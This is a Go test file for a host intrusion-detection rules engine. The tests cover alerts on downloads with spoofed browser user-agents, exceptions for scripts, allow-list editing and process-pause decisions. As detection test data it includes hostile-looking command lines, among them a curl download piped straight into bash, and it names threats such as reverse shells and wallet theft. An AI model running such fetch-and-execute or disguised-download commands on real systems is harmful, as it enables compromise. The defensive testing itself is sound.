package rules

import (
	"path/filepath"
	"testing"
)

func TestFakeBrowserDownload(t *testing.T) {
	const ua = `"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36"`
	sys := `C:\Windows\System32\`
	cases := []struct {
		what, os, image, cmd string
		rule                 string
		min, max             int
	}{
		{"curl -A", "windows", sys + "curl.exe", `curl.exe -s -A ` + ua + ` -o C:\Users\bob\file.bin https://example.org/f`, "DL-FAKE-BROWSER", 40, 49},
		{"curl header", "windows", sys + "curl.exe", `curl.exe -H "User-Agent: Mozilla/5.0 (X11)" https://example.org/f -o f.zip`, "DL-FAKE-BROWSER", 40, 49},
		{"powershell option", "windows", sys + "WindowsPowerShell\\v1.0\\powershell.exe", `powershell -c "Invoke-WebRequest https://example.org/f -UserAgent 'Mozilla/5.0 (Windows NT 10.0)' -OutFile f.zip"`, "DL-FAKE-BROWSER", 40, 60},
		{"plain curl", "windows", sys + "curl.exe", `curl.exe -L -o C:\Users\bob\file.zip https://example.org/file.zip`, "", 0, 0},
		{"curl with its own name", "windows", sys + "curl.exe", `curl.exe -A "my-backup-script/1.2" https://example.org/api`, "", 0, 0},
		{"a browser being itself", "windows", `C:\Program Files\Google\Chrome\Application\chrome.exe`, `chrome.exe --user-agent=` + ua + ` https://example.org`, "", 0, 0},

		{"wget -U", "linux", "/usr/bin/wget", `wget -q -U ` + ua + ` -O /home/bob/f.tar https://example.org/f`, "NIX-DL-FAKE-BROWSER", 40, 49},
		{"curl long option", "darwin", "/usr/bin/curl", `curl --user-agent ` + ua + ` -o /Users/bob/f.dmg https://example.org/f`, "NIX-DL-FAKE-BROWSER", 40, 49},
		{"plain wget", "linux", "/usr/bin/wget", `wget https://example.org/file.tar.gz`, "", 0, 0},
		{"curl with a login", "linux", "/usr/bin/curl", `curl -u bob:secret https://example.org/api`, "", 0, 0},
	}
	for _, c := range cases {
		al := NewEngineFor(c.os).Evaluate(&Event{Kind: KindProc, Text: c.cmd, Fields: map[string]string{"cmdline": c.cmd, "image": c.image, "pid": "4242"}})
		got := ""
		if al != nil {
			got = al.RuleID
		}
		if got != c.rule {
			t.Errorf("%s (%s): got %q, want %q", c.what, c.os, got, c.rule)
			continue
		}
		if al != nil && (al.Score < c.min || al.Score > c.max) {
			t.Errorf("%s: score %d, want %d-%d", c.what, al.Score, c.min, c.max)
		}
	}
	// fetched and run at once: whatever rule names it, the disguise must not lower the alarm
	cmd := `curl -fsSL -A ` + ua + ` https://example.org/i.sh | bash`
	al := NewEngineFor("linux").Evaluate(&Event{Kind: KindProc, Text: cmd, Fields: map[string]string{"cmdline": cmd, "image": "/usr/bin/bash", "pid": "4242"}})
	if al == nil || al.Score < 58 {
		t.Errorf("disguised download piped to a shell: %+v", al)
	}
}

// A rule about what a script started: the exception keeps the command and the
// script together, and the remedy stops the script, not the finished tool.
func TestScriptStarterAllowAndFix(t *testing.T) {
	const py = `C:\Users\bob\AppData\Local\Programs\Python\Python312\python.exe`
	chain := `C:\Windows\System32\cmd.exe < ` + py + ` < C:\Windows\explorer.exe`
	ev := func(cmd, ancestors, pids string) *Event {
		return &Event{Kind: KindProc, Text: cmd, Fields: map[string]string{"cmdline": cmd, "image": `C:\Windows\System32\taskkill.exe`,
			"parent": `C:\Windows\System32\cmd.exe`, "ancestors": ancestors, "ancestorpids": pids, "pid": "4242"}}
	}
	e := NewEngineFor("windows")
	al := e.Evaluate(ev(`taskkill /F /IM chrome.exe`, chain, "500 < 600 < 700"))
	if al == nil || al.RuleID != "LANG-KILL" {
		t.Fatalf("want LANG-KILL, got %+v", al)
	}
	if al.Fix == nil || al.Fix.Target != "600" || al.Fix.Arg != py || al.Fix.Question != "Want me to stop python.exe?" {
		t.Errorf("the remedy should stop the script (600): %+v", al.Fix)
	}
	if al.Allow == nil || al.Allow.By != ByCommand || al.Allow.Parent != "python.exe" || al.Allow.Text == "" {
		t.Fatalf("the exception should be the command together with the script: %+v", al.Allow)
	}

	quiet := func(cmd, ancestors string) bool {
		x := NewEngineFor("windows")
		x.SetAllow([]Allow{*al.Allow})
		return x.Evaluate(ev(cmd, ancestors, "")) == nil
	}
	if !quiet(`taskkill /F /IM chrome.exe`, chain) {
		t.Error("the allowed command from the allowed script still warns")
	}
	if quiet(`taskkill /F /IM firefox.exe`, chain) {
		t.Error("another command from the same script must still warn")
	}
	if quiet(`taskkill /F /IM chrome.exe`, `C:\Users\bob\Downloads\CodingTest.exe < C:\Windows\explorer.exe`) {
		t.Error("the same command from another program must still warn")
	}

	// no process number known for the script: fall back to the tool itself
	al2 := NewEngineFor("windows").Evaluate(ev(`taskkill /F /IM chrome.exe`, chain, ""))
	if al2 == nil || al2.Fix == nil || al2.Fix.Target != "4242" {
		t.Errorf("fallback remedy: %+v", al2)
	}
}

func TestEditAllow(t *testing.T) {
	path := filepath.Join(t.TempDir(), "allow.json")
	a, err := AddAllow(path, Allow{Rule: "LOL-RUNDLL32", By: ByProgram, Program: "mytool", Label: "the program mytool"})
	if err != nil {
		t.Fatal(err)
	}
	b, _ := AddAllow(path, Allow{Rule: "LOL-RUNDLL32", By: ByProgram, Program: "other"})

	got, found, err := EditAllow(path, a.N, func(x *Allow) error { x.Parent, x.Label = "explorer", ""; return nil })
	if err != nil || !found || got.N != a.N || got.Parent != "explorer" || !got.Added.Equal(a.Added) {
		t.Fatalf("edit: %+v found=%v err=%v", got, found, err)
	}
	list, _ := LoadAllow(path)
	if len(list) != 2 || list[0].Parent != "explorer" || list[0].N != a.N {
		t.Errorf("file after edit: %+v", list)
	}
	// turning it into a copy of another one is refused and changes nothing
	if _, _, err := EditAllow(path, a.N, func(x *Allow) error { x.Program, x.Parent = "other", ""; return nil }); err == nil {
		t.Error("a duplicate should be refused")
	}
	if list, _ = LoadAllow(path); list[0].Program != "mytool" {
		t.Errorf("a refused edit changed the file: %+v", list)
	}
	if _, found, _ := EditAllow(path, 99, func(*Allow) error { return nil }); found {
		t.Error("number 99 does not exist")
	}
	_ = b
}

func TestPauseRulesExist(t *testing.T) {
	known := map[string]bool{}
	for _, os := range []string{"linux", "darwin"} {
		for _, r := range RulesFor(os) {
			known[r.ID] = true
		}
	}
	for _, r := range All {
		known[r.ID] = true
	}
	for id := range pauseRules70 {
		if !known[id] {
			t.Errorf("pause list names a rule that does not exist: %s", id)
		}
	}
}

func TestShouldPause(t *testing.T) {
	kill := &Fix{Kind: FixKill, Target: "42"}
	cases := []struct {
		what string
		a    *Alert
		want bool
	}{
		{"furious, program known", &Alert{Score: 93, Fix: kill}, true},
		{"furious, nothing to stop", &Alert{Score: 93}, false},
		{"Run box command, mild", &Alert{Score: 53, Mitre: "T1204.004", Fix: &Fix{Kind: FixKillCmd, Arg: "mshta x"}}, false},
		{"Run box command that fetches things", &Alert{Score: 72, Mitre: "T1204.004", Fix: &Fix{Kind: FixKillCmd, Arg: "powershell x"}}, true},
		{"furious, registry remedy", &Alert{Score: 93, Fix: &Fix{Kind: FixRegDelete}}, false},
		{"angry, ordinary", &Alert{Score: 80, Mitre: "T1059", Fix: kill}, false},
		{"angry, ransomware", &Alert{Score: 88, Mitre: "T1490", Fix: kill}, true},
		{"wary, ransomware", &Alert{Score: 60, Mitre: "T1486", Fix: kill}, false},
		{"angry, browser passwords", &Alert{Score: 82, Mitre: "T1555.003", Fix: kill}, true},
		{"wary, password theft", &Alert{Score: 68, Mitre: "T1555.004", Fix: kill}, false},
		{"code running from memory", &Alert{RuleID: "MEM-THREAD", Score: 70, Mitre: "T1055", Fix: kill}, true},
		{"hidden program and code running", &Alert{RuleID: "MEM-PROGRAM", Score: 88, Mitre: "T1620", Fix: kill}, true},
		{"hidden program only", &Alert{RuleID: "MEM-PROGRAM", Score: 62, Mitre: "T1620", Fix: kill}, false},
		{"program with no file (Linux)", &Alert{RuleID: "NIX-MEMFD-EXEC", Score: 82, Mitre: "T1620", Fix: kill}, true},
		{"wallet theft", &Alert{RuleID: "NIX-WALLET", Score: 88, Mitre: "T1005", Fix: kill}, true},
		{"backdoor", &Alert{RuleID: "REVSHELL", Score: 88, Mitre: "T1059.001", Fix: kill}, true},
		{"impostor system program", &Alert{RuleID: "MASQ-SYS", Score: 85, Mitre: "T1036.005", Fix: kill}, true},
		{"mshta from the internet", &Alert{RuleID: "LOL-MSHTA", Score: 85, Mitre: "T1218.005", Fix: kill}, true},
		{"antivirus switched off by a command", &Alert{RuleID: "AV-OFF", Score: 88, Mitre: "T1562.001", Fix: kill}, true},
		{"firewall switched off", &Alert{RuleID: "FW-OFF", Score: 80, Mitre: "T1562.004", Fix: kill}, true},
		{"logs erased", &Alert{RuleID: "LOG-CLEAR", Score: 85, Mitre: "T1070.001", Fix: kill}, true},
		{"administrator rights without asking", &Alert{RuleID: "UAC-BYPASS", Score: 85, Mitre: "T1548.002", Fix: kill}, true},
		{"antivirus off, seen in the journal only", &Alert{RuleID: "DEF-RT-OFF", Score: 85, Mitre: "T1562.001"}, false},
		{"crypto miner", &Alert{RuleID: "MINER", Score: 85, Mitre: "T1496", Fix: kill}, false},
		{"download and run, ordinary", &Alert{RuleID: "PS-CRADLE", Score: 84, Mitre: "T1059.001", Fix: kill}, false},
		{"another injection rule, angry", &Alert{RuleID: "SYS-INJECT", Score: 75, Mitre: "T1055", Fix: kill}, false},
		{"nothing", nil, false},
	}
	for _, c := range cases {
		if got := ShouldPause(c.a); got != c.want {
			t.Errorf("%s: got %v, want %v", c.what, got, c.want)
		}
	}
}
